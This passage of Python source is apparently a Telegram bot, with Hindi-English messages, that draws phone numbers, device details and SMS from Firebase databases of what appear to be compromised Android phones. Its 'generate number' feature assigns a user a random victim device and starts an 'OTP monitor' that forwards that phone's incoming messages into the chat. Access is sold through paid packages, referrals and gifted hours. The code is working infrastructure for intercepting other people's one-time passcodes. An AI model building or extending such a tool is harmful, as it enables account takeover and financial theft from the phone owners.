        r"|(?P<bt>`(?P<bt_inner>[^`]+)`)",
        re.DOTALL | re.IGNORECASE,
    )
    for match in pattern.finditer(raw):
        pieces.append(convert_plain(raw[cursor:match.start()]))
        if match.group("html_code"):
            inner = match.group("html_inner")
            pieces.append(f"<code>{html_escape(inner, quote=False)}</code>")
        elif match.group("html_b"):
            pieces.append(f"<b>{convert_plain(match.group('b_inner'))}</b>")
        elif match.group("html_i"):
            pieces.append(f"<i>{convert_plain(match.group('i_inner'))}</i>")
        elif match.group("tg_emoji"):
            pieces.append(
                f'<tg-emoji emoji-id="{match.group("eid")}">'
                f'{match.group("efb")}</tg-emoji>'
            )
        else:
            pieces.append(f"<code>{html_escape(match.group('bt_inner'), quote=False)}</code>")
        cursor = match.end()
    pieces.append(convert_plain(raw[cursor:]))
    return f"<blockquote>{''.join(pieces)}</blockquote>"


def styled_button(text: str, callback_data: str, style: str = None,
                  icon_custom_emoji_id: str = None, icon: str = None):
    """Create button. Pass icon='check' (PE key) or icon_custom_emoji_id=raw id."""
    kwargs = {"callback_data": callback_data}
    eid = icon_custom_emoji_id or (pe_id(icon) if icon else "")
    api_kwargs = {}
    if style:
        api_kwargs["style"] = style
    if eid:
        api_kwargs["icon_custom_emoji_id"] = eid
    if api_kwargs:
        kwargs["api_kwargs"] = api_kwargs
    try:
        return InlineKeyboardButton(text, **kwargs)
    except TypeError:
        try:
            if eid:
                return InlineKeyboardButton(
                    text, callback_data=callback_data,
                    icon_custom_emoji_id=eid)
        except TypeError:
            pass
        return InlineKeyboardButton(text, callback_data=callback_data)


# ============================================================
# TIME FORMATTER
# ============================================================
def _format_time(ts_key) -> str:
    if not ts_key:
        return "Unknown"
    try:
        s = str(ts_key).strip()
        if re.fullmatch(r'\d+', s):
            n = int(s)
            if n > 10**12:
                n = n // 1000
            elif n < 10**9:
                return s
            dt = datetime.fromtimestamp(n)
            return dt.strftime("%d-%m-%Y | %I:%M:%S %p")
        return s
    except Exception:
        return str(ts_key)


# ============================================================
# ADMIN KEYBOARDS
# ============================================================
def admin_panel_kb():
    maintenance_label = "TURN BOT ON" if maintenance_mode else "TURN BOT OFF"
    maint_icon = "online" if maintenance_mode else "red"
    captcha_label = "CAPTCHA ON" if captcha_enabled else "CAPTCHA OFF"
    captcha_icon = "lock" if captcha_enabled else "unlock"
    return InlineKeyboardMarkup([
        [styled_button("ADD FIREBASE", "admin_add_firebase", "success", icon="zap")],
        [styled_button("BULK ADD FIREBASE", "admin_bulk_firebase", "primary", icon="rocket")],
        [styled_button("MANAGE FIREBASES", "admin_manage_fb", "primary", icon="eyes")],
        [styled_button("BOT STATISTICS", "admin_stats", "primary", icon="chart")],
        [styled_button("GIFT ACCESS", "admin_gift_access", "success", icon="gift")],
        [styled_button("BUY PACKAGES", "admin_packages", "success", icon="diamond")],
        [styled_button("REFERRAL HOURS", "admin_ref_hours", "primary", icon="gift")],
        [styled_button("JOINING BONUS", "admin_join_bonus", "success", icon="tada")],
        [styled_button("UPI SETTINGS", "admin_upi", "primary", icon="key")],
        [styled_button("BROADCAST", "admin_broadcast", "success", icon="announce")],
        [styled_button(maintenance_label, "admin_toggle_maintenance", "danger", icon=maint_icon)],
        [styled_button(captcha_label, "admin_toggle_captcha", "primary", icon=captcha_icon)],
        [styled_button("ADD FORCE JOIN CHANNEL", "admin_add_channel", "success", icon="pin")],
        [styled_button("FORCE JOIN CHANNELS", "admin_channels", "primary", icon="shield")],
    ])


def admin_gift_kb():
    return InlineKeyboardMarkup([
        [styled_button("GIFT SINGLE USER", "admin_gift_single", "primary", icon="gift")],
        [styled_button("GIFT ALL USERS", "admin_gift_all", "success", icon="party")],
        [styled_button("ADMIN PANEL", "admin_back", "danger", icon="back")],
    ])


def admin_firebases_kb():
    rows = []
    if not global_fb_list:
        rows.append([styled_button("ADD FIREBASE", "admin_add_firebase", "success", icon="zap")])
        rows.append([styled_button("BULK ADD FIREBASE", "admin_bulk_firebase", "primary", icon="rocket")])
    else:
        for i, (url, tag) in enumerate(global_fb_list):
            rows.append([styled_button(str(tag), f"admin_fb_info:{i}", "primary", icon="fire")])
            rows.append([
                styled_button("REFRESH", f"admin_fb_refresh:{i}", "success", icon="zap"),
                styled_button("DELETE", f"admin_fb_delete:{i}", "danger", icon="cross"),
            ])
        if len(global_fb_list) < MAX_FIREBASES:
            rows.append([
                styled_button("ADD FIREBASE", "admin_add_firebase", "success", icon="zap"),
                styled_button("BULK ADD", "admin_bulk_firebase", "primary", icon="rocket"),
            ])
        rows.append([styled_button("REMOVE ALL FIREBASE", "admin_fb_clear_all", "danger", icon="alert")])
    rows.append([styled_button("ADMIN PANEL", "admin_back", "danger", icon="back")])
    return InlineKeyboardMarkup(rows)


def admin_back_kb():
    return InlineKeyboardMarkup([
        [styled_button("ADMIN PANEL", "admin_back", "danger", icon="back")]])


def admin_channels_kb():
    rows = []
    for index, channel in enumerate(REQUIRED_CHANNELS):
        rows.append([styled_button(
            f"REMOVE {channel.get('label', channel.get('id', '?'))[:35]}",
            f"admin_remove_channel:{index}", "danger", icon="cross")])
    rows.append([styled_button("ADD CHANNEL", "admin_add_channel", "success", icon="pin")])
    rows.append([styled_button("ADMIN PANEL", "admin_back", "primary", icon="back")])
    return InlineKeyboardMarkup(rows)


DEVICES_PER_PAGE = 6


def device_list_kb(devices: Dict[str, dict], mode: str = "online", page: int = 0):
    items = list(devices.items())[:80]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    start = page * DEVICES_PER_PAGE
    page_items = items[start:start + DEVICES_PER_PAGE]
    rows = []
    for cid, info in page_items:
        phone = str(info.get("phone") or "").strip()
        label = str(cid)
        if phone and phone not in ("—", "N/A"):
            label += f"  |  {phone}"
        rows.append([styled_button(label[:60], f"dev:{cid}", "success", icon="online")])
    nav = []
    if page > 0:
        nav.append(styled_button("PREV", f"devpage:{page-1}", "primary", icon="back"))
    nav.append(styled_button(f"{page+1}/{total_pages}", "noop", icon="pin"))
    if page < total_pages - 1:
        nav.append(styled_button("NEXT", f"devpage:{page+1}", "primary", icon="plane"))
    rows.append(nav)
    rows.append([styled_button("REFRESH", "scan_active", "primary", icon="zap")])
    rows.append([styled_button("BACK", "menu_back", "danger", icon="back")])
    return InlineKeyboardMarkup(rows)


def device_actions_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup([
        [styled_button("LAST 5 SMS", f"sms:{device_id}", "primary", icon="mail")],
        [styled_button("GENERATE AGAIN", "generate_number", "success", icon="zap")],
        [styled_button("BACK TO DEVICE LIST", "device_list", "danger", icon="back")],
    ])


def sms_view_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup([
        [styled_button("REFRESH", f"sms_refresh:{device_id}", "primary", icon="zap")],
        [styled_button("GENERATE AGAIN", "generate_number", "success", icon="rocket")],
        [styled_button("BACK TO DEVICE", f"dev:{device_id}", "danger", icon="back")],
    ])


def sms_monitor_kb(device_id: str):
    return InlineKeyboardMarkup([
        [styled_button("STOP SMS MONITOR", f"smsmon_stop:{device_id}", "danger", icon="cross")],
        [styled_button("BACK TO DEVICE", f"dev:{device_id}", "primary", icon="back")],
    ])


def manage_fb_kb(uid: int):
    sess = user_sessions.get(uid, {})
    fb_list = sess.get("fb_list", [])
    rows = []
    for i, (url, tag) in enumerate(fb_list):
        short = fb_host_short(url)
        rows.append([styled_button(f"{tag} — {short}", f"fbnoop:{i}", "primary", icon="fire")])
        rows.append([
            styled_button("VIEW", f"scan_fb:{i}", "success", icon="eyes"),
            styled_button("DELETE", f"delete_fb:{i}", "danger", icon="cross"),
        ])
    if len(fb_list) < MAX_FIREBASES:
        rows.append([styled_button("ADD FIREBASE", "add_fb", "success", icon="zap")])
    return InlineKeyboardMarkup(rows)


def firebase_connected_kb(uid: int):
    return InlineKeyboardMarkup([
        [styled_button("SCAN ACTIVE", "scan_active", "success", icon="search")],
        [styled_button("MANAGE FIREBASE", "manage_firebase", "primary", icon="pin")],
    ])


# ============================================================
# ADMIN PANEL LIVE
# ============================================================
def _seconds_until_next_refresh() -> int:
    elapsed = time.monotonic() - _last_refresh_time
    remaining = ADMIN_DEVICE_REFRESH_INTERVAL - elapsed
    return max(0, int(remaining))


def _build_admin_fb_text() -> str:
    if not global_fb_list:
        return ("📋 *Manage Firebases*\n\n"
                "Abhi koi Firebase add nahi hai.\n"
                "➕ ADD FIREBASE se URL add karo.")
    lines = ["📋 *Manage Firebases*\n"]
    per_fb = global_device_cache.get("per_fb", {}) or {}
    for url, tag in global_fb_list:
        counts = per_fb.get(tag) or {}
        online = int(counts.get("online", 0))
        offline = int(counts.get("offline", 0))
        lines.append(f"*{tag}*\n   🟢 {online}  |  🔴 {offline}  |  📊 {online + offline}")
    lines.append(f"\nTotal panels: {len(global_fb_list)}/{MAX_FIREBASES}")
    lines.append(f"Cache: `{global_device_cache.get('updated_at') or 'not loaded'}`")
    remaining = _seconds_until_next_refresh()
    mins, secs = divmod(remaining, 60)
    lines.append(f"\n⏳ Next auto-refresh in: *{mins}:{secs:02d}*")
    lines.append("🔄 REFRESH se abhi update karo.")
    return "\n".join(lines)


async def _admin_panel_live_loop(bot, uid: int, chat_id: int, message_id: int):
    last_rendered = ""
    try:
        while True:
            await asyncio.sleep(ADMIN_PANEL_EDIT_INTERVAL)
            if uid not in admin_panel_live_tasks:
                break
            text = _build_admin_fb_text()
            if text == last_rendered:
                continue
            try:
                await bot.edit_message_text(
                    chat_id=chat_id, message_id=message_id, text=text,
                    parse_mode="Markdown", reply_markup=admin_firebases_kb())
                last_rendered = text
            except Exception as exc:
                msg = str(exc).lower()
                if "message is not modified" in msg:
                    last_rendered = text
                    continue
                if "message to edit not found" in msg or "message can't be edited" in msg:
                    break
                logger.info("admin panel live edit failed: %s", exc)
    except asyncio.CancelledError:
        raise
    except Exception as exc:
        logger.error("admin panel live loop crashed: %s", exc)
    finally:
        admin_panel_live_tasks.pop(uid, None)


def _stop_admin_panel_live_task(uid: int):
    task = admin_panel_live_tasks.pop(uid, None)
    if task and not task.done():
        task.cancel()


async def _start_admin_panel_live_task(bot, uid: int, chat_id: int, message_id: int):
    _stop_admin_panel_live_task(uid)
    task = asyncio.create_task(_admin_panel_live_loop(bot, uid, chat_id, message_id))
    admin_panel_live_tasks[uid] = task


# ============================================================
# SESSION
# ============================================================
async def _ensure_session(uid: int):
    sess = user_sessions.get(uid)
    if not sess:
        sess = {"fb_list": [], "active_fb_idx": 0, "devices": {},
                "current_device": "", "mode": "online",
                "awaiting_fb_add": False, "device_page": 0}
        user_sessions[uid] = sess
    return sess


async def _show_cached_device_list(q, sess):
    devices = sess.get("devices", {})
    page = int(sess.get("device_page", 0) or 0)
    items = list(devices.items())[:80]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    sess["device_page"] = page
    online_count = sess.get("online_count", 0)
    offline_count = sess.get("offline_count", 0)
    total_count = sess.get("total_count", online_count + offline_count)
    await q.edit_message_text(
        f"{pe('zap')} <b>DEVICES INFO</b>\n\n"
        f"{pe('online')} ONLINE : {online_count}\n"
        f"{pe('red')} OFFLINE : {offline_count}\n"
        f"{pe('chart')} TOTAL : {total_count}\n"
        f"{pe('eyes')} Firebase: {len(sess.get('fb_list', []))}\n\n"
        f"{pe('down')} Tap a device below.",
        parse_mode="HTML",
        reply_markup=device_list_kb(devices, mode="online", page=page))

# ============================================================
# DEVICE VIEW BUILDER (reusable)
# ============================================================
def _build_device_view(device_id: str, info: dict):
    """Device info — premium emoji only. Requires parse_mode=HTML."""
    tag = info.get("fb_tag", "?")
    real_cid = info.get("real_cid", device_id)
    raw = info.get("raw") or {}
    phone = info.get("phone") or "N/A"
    online = bool(info.get("online"))
    network = raw.get("network") or raw.get("operator") or "—"
    android = raw.get("android") or raw.get("androidVersion") or raw.get("os") or "—"
    battery = raw.get("battery") or raw.get("batteryLevel") or "—"
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"
    status = f"{pe('online')} ONLINE" if online else f"{pe('red')} OFFLINE"
    text = (
        f"{pe('zap')} <code>{html_escape(str(real_cid))}</code>\n\n"
        f"{pe('eyes')} Firebase: <code>{html_escape(str(tag))}</code>\n"
        f"{pe('shield')} ID: <code>{html_escape(str(real_cid))}</code>\n"
        f"{pe('announce')} Status: {status}\n"
        f"{pe('pin')} Phone: <code>{html_escape(str(phone))}</code>\n"
        f"{pe('chart')} Network: {html_escape(str(network))}\n"
        f"{pe('flag')} Android: {html_escape(str(android))}\n"
        f"{pe('check')} Battery: {html_escape(str(battery))}"
    )
    mode = "online" if online else "offline"
    return text, device_actions_kb(device_id, mode), mode


async def _show_device_view(q, sess, device_id: str):
    """Show device info screen, with fallback rebuild if info is missing."""
    info = sess.get("devices", {}).get(device_id)
    if not info:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(q.from_user.id, parsed_tag)
        if fb_url:
            info = {
                "fb_url": fb_url,
                "fb_tag": parsed_tag,
                "real_cid": parsed_cid,
                "phone": "",
                "online": True,
                "raw": {},
            }
            sess.setdefault("devices", {})[device_id] = info
        else:
            await _safe_edit_callback_message(
                q,
                f"{pe('cross')} Device not found.\n\nPlease tap REFRESH.",
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([
                    [styled_button("REFRESH", "scan_active", "primary", icon="zap")],
                    [styled_button("BACK", "menu_back", "danger", icon="back")],
                ]))
            return False
    text, markup, mode = _build_device_view(device_id, info)
    sess["current_device"] = device_id
    sess["mode"] = mode
    await _safe_edit_callback_message(q, text, parse_mode="HTML",
                                       reply_markup=markup)
    return True


# ============================================================
# /start
# ============================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    first_name = update.effective_user.first_name or "User"
    username = update.effective_user.username or str(uid)

    is_new_user = uid not in known_users
    if is_new_user:
        known_users.add(uid)
        _save_user_ids()

    _ensure_user_record(uid)
    context.user_data.pop("force_join_captcha", None)
    context.user_data.pop("force_join_verified", None)

    # One-time joining bonus for brand-new users
    bonus_hours = 0.0
    if is_new_user:
        bonus_hours = try_grant_joining_bonus(uid)
        if bonus_hours > 0:
            context.user_data["join_bonus_notice"] = bonus_hours

    # --- Referral ---
    if update.message and update.message.text and " " in update.message.text:
        parts = update.message.text.split(maxsplit=1)
        if len(parts) > 1 and parts[1].startswith("ref_"):
            try:
                referrer_id = int(parts[1][4:])
                result = await process_referral(referrer_id, uid)
                if result["success"]:
                    try:
                        ref_msg = _bold_blockquote(
                            "🎉 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗦𝗨𝗖𝗖𝗘𝗦𝗦\n\n"
                            f"👤 @{username} 𝗝𝗢𝗜𝗡𝗘𝗗 𝗨𝗦𝗜𝗡𝗚 𝗬𝗢𝗨𝗥 𝗟𝗜𝗡𝗞\n\n"
                            f"⏳ +{_bold_num(get_referral_hours())} 𝗛𝗢𝗨𝗥𝗦 𝗔𝗖𝗖𝗘𝗦𝗦 𝗔𝗗𝗗𝗘𝗗\n"
                            f"📊 𝗔𝗖𝗖𝗘𝗦𝗦 : {result.get('referrer_remaining', 'N/A')}")
                        await context.bot.send_message(
                            chat_id=referrer_id, text=ref_msg, parse_mode="HTML")
                    except Exception as exc:
                        logger.exception(
                            f"[REFERRAL] notification failed: referrer={referrer_id}, err={exc}")
            except (ValueError, TypeError):
                pass

    # --- Access check (force join + captcha + time) ---
    if not await _require_access(update, context):
        return

    stop_sms_monitor(uid)
    _stop_admin_panel_live_task(uid)
    sess = await _ensure_session(uid)
    sess["devices"] = {}
    sess["current_device"] = ""
    sess["mode"] = "online"
    sess["awaiting_fb_add"] = False
    context.user_data.pop("awaiting_url", None)
    context.user_data.pop("awaiting_fb_add", None)

    # join_bonus_notice is shown inside _send_main_menu (works after captcha too)
    await _send_main_menu(context, update.effective_chat.id, first_name, uid)


# ============================================================
# GENERATE NUMBER
# ============================================================
async def _safe_edit_callback_message(q, text: str, *, parse_mode=None, reply_markup=None):
    """Edit callback message whether it is a photo (caption) or a text message."""
    msg = q.message
    is_photo = bool(getattr(msg, "photo", None))
    try:
        if is_photo:
            await q.edit_message_caption(
                caption=text, parse_mode=parse_mode, reply_markup=reply_markup)
        else:
            await q.edit_message_text(
                text, parse_mode=parse_mode, reply_markup=reply_markup)
        return True
    except Exception as e1:
        err = str(e1).lower()
        if "message is not modified" in err:
            return True
        try:
            await msg.delete()
        except Exception:
            pass
        try:
            await q.bot.send_message(
                chat_id=msg.chat_id, text=text,
                parse_mode=parse_mode, reply_markup=reply_markup)
            return True
        except Exception as e2:
            logger.error("safe edit failed: %s | fallback: %s", e1, e2)
            return False


async def generate_number_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    chat_id = q.message.chat_id
    sess = await _ensure_session(uid)

    if not global_fb_list:
        await _safe_edit_callback_message(
            q,
            "⚠️ *No numbers available right now.*\n\n"
            "Admin ne abhi koi Firebase add nahi kiya.\n"
            "Thodi der baad try karo.",
            parse_mode="Markdown", reply_markup=connect_inline_kb())
        return

    await _safe_edit_callback_message(q, "⚡ Generating from ready devices...")
    devices = dict(global_device_cache.get("devices") or {})
    sess["fb_list"] = list(global_fb_list)

    if not devices:
        await _safe_edit_callback_message(
            q,
            "⚠️ *Abhi ready online number nahi hai.*\n\n"
            "Admin device snapshot background me refresh ho raha hai.",
            parse_mode="Markdown", reply_markup=connect_inline_kb())
        return

    device_id, info = random.choice(list(devices.items()))
    sess["devices"] = {device_id: info}
    sess["current_device"] = device_id
    sess["mode"] = "online"

    tag = info.get("fb_tag", "?")
    real_cid = info.get("real_cid", device_id)
    phone = info.get("phone") or "N/A"
    raw = info.get("raw") or {}
    network = raw.get("network") or raw.get("operator") or "—"
    android = raw.get("android") or raw.get("androidVersion") or raw.get("os") or "—"
    battery = raw.get("battery") or raw.get("batteryLevel") or "—"
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"

    stop_sms_monitor(uid)

    # Delete previous SMS messages
    current_state = sms_monitor_state.get(uid)
    if current_state:
        message_ids = current_state.get("sent_message_ids", [])
        if message_ids:
            try:
                for msg_id in message_ids:
                    await context.bot.delete_message(chat_id=chat_id, message_id=msg_id)
                    await asyncio.sleep(0.1)  # Small delay between deletes
            except Exception as e:
                logger.warning(f"could not delete old SMS messages: {e}")

    baseline_fingerprints = set()
    try:
        baseline_pairs = await fetch_last_sms(info.get("fb_url", ""), real_cid, limit=50)
        baseline_fingerprints = {
            _msg_fingerprint(key, message) for key, message in baseline_pairs
        }
        logger.info("[SMS MONITOR] baseline uid=%s device=%s count=%d",
                    uid, device_id, len(baseline_fingerprints))
    except Exception as exc:
        logger.warning("SMS baseline unavailable: %s", exc)

    start_sms_monitor(
        context.bot, uid, chat_id, device_id, unlimited=True,
        baseline_fingerprints=baseline_fingerprints,
        fb_url=info.get("fb_url", ""))

    text_msg = (
        f"{pe('rocket')} <b>NUMBER GENERATED</b>\n\n"
        f"{pe('pin')} Device: <code>{html_escape(str(real_cid))}</code>\n"
        f"{pe('announce')} Phone: <code>{html_escape(str(phone))}</code>\n"
        f"{pe('eyes')} Panel: <code>{html_escape(str(tag))}</code>\n"
        f"{pe('online')} Status: ONLINE\n"
        f"{pe('chart')} Network: {html_escape(str(network))}\n"
        f"{pe('flag')} Android: {html_escape(str(android))}\n"
        f"{pe('check')} Battery: {html_escape(str(battery))}\n\n"
        f"{pe('zap')} <b>OTP MONITOR ON</b>\n"
        f"Naya OTP is chat me aayega.\n"
        f"Dubara GENERATE pe purana monitor band + messages delete."
    )
    await _safe_edit_callback_message(
        q, _bold_blockquote(text_msg), parse_mode="HTML",
        reply_markup=device_actions_kb(device_id, "online"))


# ============================================================
# ADMIN COMMAND
# ============================================================
async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid not in ADMIN_IDS:
        await update.message.reply_text("⛔ Admin only.")
        return
    _stop_admin_panel_live_task(uid)
    await update.message.reply_text(
        "🛠 *Admin Panel*\n\nSelect an action:",
        parse_mode="Markdown", reply_markup=admin_panel_kb())


# ============================================================
# CAPTCHA INPUT
# ============================================================
async def captcha_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if "force_join_captcha" not in context.user_data:
        return
    raw = (update.message.text or "").strip()
    try:
        answer = int(re.sub(r"\D", "", raw))
    except ValueError:
        await update.message.reply_text(
            _bold_blockquote("❌ 𝗪𝗥𝗢𝗡𝗚 𝗔𝗡𝗦𝗪𝗘𝗥\n\n🧮 Sirf number bhejein."),
            parse_mode="HTML")
        return
    if answer != context.user_data.get("force_join_captcha"):
        question, new_answer = _new_math_captcha()
        context.user_data["force_join_captcha"] = new_answer
        await update.message.reply_text(
            _bold_blockquote(f"❌ 𝗪𝗥𝗢𝗡𝗚 𝗔𝗡𝗦𝗪𝗘𝗥\n\n🧮 Try: {question} = ?"),
            parse_mode="HTML")
        return
    context.user_data.pop("force_join_captcha", None)
    context.user_data["force_join_verified"] = True
    verified_access_users.add(update.effective_user.id)

    await update.message.reply_text(
        _bold_blockquote("✅ 𝗖𝗔𝗣𝗧𝗖𝗛𝗔 𝗩𝗘𝗥𝗜𝗙𝗜𝗘𝗗\n\n✅ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗚𝗥𝗔𝗡𝗧𝗘𝗗!"),
        parse_mode="HTML")

    await _send_main_menu(context, update.effective_chat.id,
                          update.effective_user.first_name or "User",
                          update.effective_user.id)


# ============================================================
# ADMIN TEXT INPUT
# ============================================================
async def admin_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list
    uid = update.effective_user.id
    action = context.user_data.get("admin_action")
    if uid not in ADMIN_IDS or not action:
        return
    text = (update.message.text or "").strip()

    # ---------- GIFT SINGLE: expects "<user_id> <hours>" ----------
    if action == "gift_single":
        parts = text.split()
        if len(parts) != 2:
            await update.message.reply_text(
                "❌ Format: `<user_id> <hours>`\n"
                "Example: `123456789 5`",
                parse_mode="Markdown", reply_markup=admin_gift_kb())
            return
        try:
            target_uid = int(parts[0].strip())
            hours = float(parts[1].strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Invalid user ID or hours. Example: `123456789 5`",
                parse_mode="Markdown", reply_markup=admin_gift_kb())
            return
        if hours <= 0 or hours > GIFT_ACCESS_MAX_HOURS:
            await update.message.reply_text(
                f"❌ Hours 1 se {GIFT_ACCESS_MAX_HOURS} ke beech hone chahiye.",
                reply_markup=admin_gift_kb())
            return
        seconds = int(hours * 3600)
        _ensure_user_record(target_uid)
        grant_access(target_uid, seconds)
        context.user_data.pop("admin_action", None)
        remaining = format_remaining_time(target_uid)
        # Notify user
        notified = False
        try:
            await context.bot.send_message(
                chat_id=target_uid,
                text=_bold_blockquote(
                    "🎁 𝗔𝗖𝗖𝗘𝗦𝗦 𝗚𝗜𝗙𝗧𝗘𝗗\n\n"
                    f"⏳ 𝗚𝗶𝗳𝘁𝗲𝗱 𝗧𝗶𝗺𝗲 : {hours:g} 𝗛𝗼𝘂𝗿𝘀\n"
                    f"📊 𝗡𝗲𝘄 𝗔𝗰𝗰𝗲𝘀𝘀 : {remaining}\n\n"
                    "✅ 𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁."),
                parse_mode="HTML")
            notified = True
        except Exception as exc:
            logger.info("gift notify failed for %s: %s", target_uid, exc)
        await update.message.reply_text(
            f"✅ *Access Gifted*\n\n"
            f"👤 User: `{target_uid}`\n"
            f"⏳ Hours: `{hours:g}`\n"
            f"📊 New Access: `{remaining}`\n"
            f"📨 Notified: `{'Yes' if notified else 'No'}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    # ---------- GIFT ALL: expects "<hours>" ----------
    if action == "gift_all":
        try:
            hours = float(text.strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Invalid hours. Example: `5`",
                parse_mode="Markdown", reply_markup=admin_gift_kb())
            return
        if hours <= 0 or hours > GIFT_ACCESS_MAX_HOURS:
            await update.message.reply_text(
                f"❌ Hours 1 se {GIFT_ACCESS_MAX_HOURS} ke beech hone chahiye.",
                reply_markup=admin_gift_kb())
            return
        seconds = int(hours * 3600)
        context.user_data.pop("admin_action", None)
        sent = failed = 0
        for target_uid in list(known_users):
            _ensure_user_record(target_uid)
            grant_access(target_uid, seconds)
            remaining = format_remaining_time(target_uid)
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=_bold_blockquote(
                        "🎁 𝗔𝗖𝗖𝗘𝗦𝗦 𝗚𝗜𝗙𝗧𝗘𝗗\n\n"
                        f"⏳ 𝗚𝗶𝗳𝘁𝗲𝗱 𝗧𝗶𝗺𝗲 : {hours:g} 𝗛𝗼𝘂𝗿𝘀\n"
                        f"📊 𝗡𝗲𝘄 𝗔𝗰𝗰𝗲𝘀𝘀 : {remaining}\n\n"
                        "✅ 𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁."),
                    parse_mode="HTML")
                sent += 1
            except Exception as exc:
                failed += 1
                logger.info("gift-all notify failed for %s: %s", target_uid, exc)
        await update.message.reply_text(
            f"🎁 *Gift All Complete*\n\n"
            f"⏳ Hours: `{hours:g}`\n"
            f"👥 Total Users: `{len(known_users)}`\n"
            f"✅ Notified: `{sent}`\n"
            f"❌ Failed: `{failed}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    # ---------- ADD FIREBASE ----------
    if action == "add_firebase":
        url = normalize_fb_url(text)
        if not url:
            await update.message.reply_text("❌ Invalid Firebase URL.")
            return
        if any(u == url for u, _ in global_fb_list):
            await update.message.reply_text("⚠️ Already added.", reply_markup=admin_panel_kb())
            context.user_data.pop("admin_action", None)
            return
        if len(global_fb_list) >= MAX_FIREBASES:
            await update.message.reply_text(f"❌ Max {MAX_FIREBASES}.",
                                            reply_markup=admin_panel_kb())
            context.user_data.pop("admin_action", None)
            return
        msg = await update.message.reply_text("⏳ Validating Firebase...")
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
        try:
            clients, _ = await _try_fetch_clients(session, url)
            ok = bool(clients)
        finally:
            await session.close()
        if not ok:
            await msg.edit_text("❌ FIREBASE DEAD / empty.", reply_markup=admin_back_kb())
            return
        new_tag = f"FB{len(global_fb_list) + 1}"
        global_fb_list.append((url, new_tag))
        _save_global_firebases()
        context.user_data.pop("admin_action", None)
        await refresh_global_device_cache()
        online = offline = 0
        try:
            online, offline = await fetch_counts_from_one(url, new_tag)
        except Exception:
            pass
        await msg.edit_text(
            f"✅ *Firebase Added*\n\n🔗 `{new_tag}`\n"
            f"🟢 Online: `{online}`\n🔴 Offline: `{offline}`\n"
            f"📊 Panels: {len(global_fb_list)}/{MAX_FIREBASES}",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    # ---------- ADD CHANNEL (public @user OR private -100 id + invite) ----------
    if action == "add_channel":
        raw = text.strip()
        # Formats:
        #   @channel
        #   https://t.me/channel
        #   -1001234567890
        #   -1001234567890|Label|https://t.me/+AbCdEf
        #   -1001234567890 https://t.me/+AbCdEf
        channel_id = None
        label = None
        join_url = ""

        if "|" in raw:
            parts = [p.strip() for p in raw.split("|")]
            channel_id = parts[0]
            label = parts[1] if len(parts) > 1 and parts[1] else None
            join_url = parts[2] if len(parts) > 2 else ""
        else:
            bits = raw.split()
            channel_id = bits[0]
            if len(bits) > 1 and bits[1].startswith("http"):
                join_url = bits[1]
            elif len(bits) > 1:
                label = " ".join(bits[1:])

        # Normalize public username from t.me link
        if channel_id.startswith("https://t.me/"):
            tail = channel_id.rstrip("/").rsplit("/", 1)[-1].split("?", 1)[0]
            if tail.startswith("+"):
                await update.message.reply_text(
                    "❌ Sirf invite link se private channel add nahi hoga.\n"
                    "Format: `-100xxxx|Label|https://t.me/+invite`\n"
                    "Bot ko private channel me ADMIN banao.")
                return
            channel_id = "@" + tail

        is_private = bool(re.fullmatch(r"-100\d{5,}", str(channel_id)))
        is_public = bool(re.fullmatch(r"@[A-Za-z0-9_]{5,32}", str(channel_id)))

        if not is_private and not is_public:
            await update.message.reply_text(
                f"{pe('cross')} Invalid channel.\n\n"
                f"<b>Public:</b> <code>@mychannel</code>\n"
                f"<b>Private:</b>\n"
                f"<code>-1001234567890|My Channel|https://t.me/+AbCdEf</code>\n\n"
                f"{pe('pin')} Private channel me bot ko <b>Admin</b> banao "
                f"(can manage join requests recommended).",
                parse_mode="HTML")
            return

        if any(str(c.get("id")).lower() == str(channel_id).lower() for c in REQUIRED_CHANNELS):
            await update.message.reply_text("⚠️ Yeh channel already added hai.",
                                            reply_markup=admin_panel_kb())
            context.user_data.pop("admin_action", None)
            return

        title = label or str(channel_id)
        try:
            chat = await context.bot.get_chat(channel_id)
            title = label or (chat.title or str(channel_id))
            # Prefer chat invite link if available
            if not join_url:
                join_url = getattr(chat, "invite_link", None) or ""
            if not join_url and is_public:
                join_url = f"https://t.me/{str(channel_id).lstrip('@')}"
        except Exception as exc:
            logger.warning("admin channel validation failed: %s", exc)
            if is_private and join_url:
                # Allow storing private channel even if get_chat fails, if invite given
                logger.warning("storing private channel without get_chat: %s", channel_id)
            else:
                await update.message.reply_text(
                    f"{pe('cross')} Channel nahi mila / bot access nahi.\n"
                    f"Private channel: bot ko admin banao + numeric id use karo.",
                    parse_mode="HTML")
                return

        if not join_url:
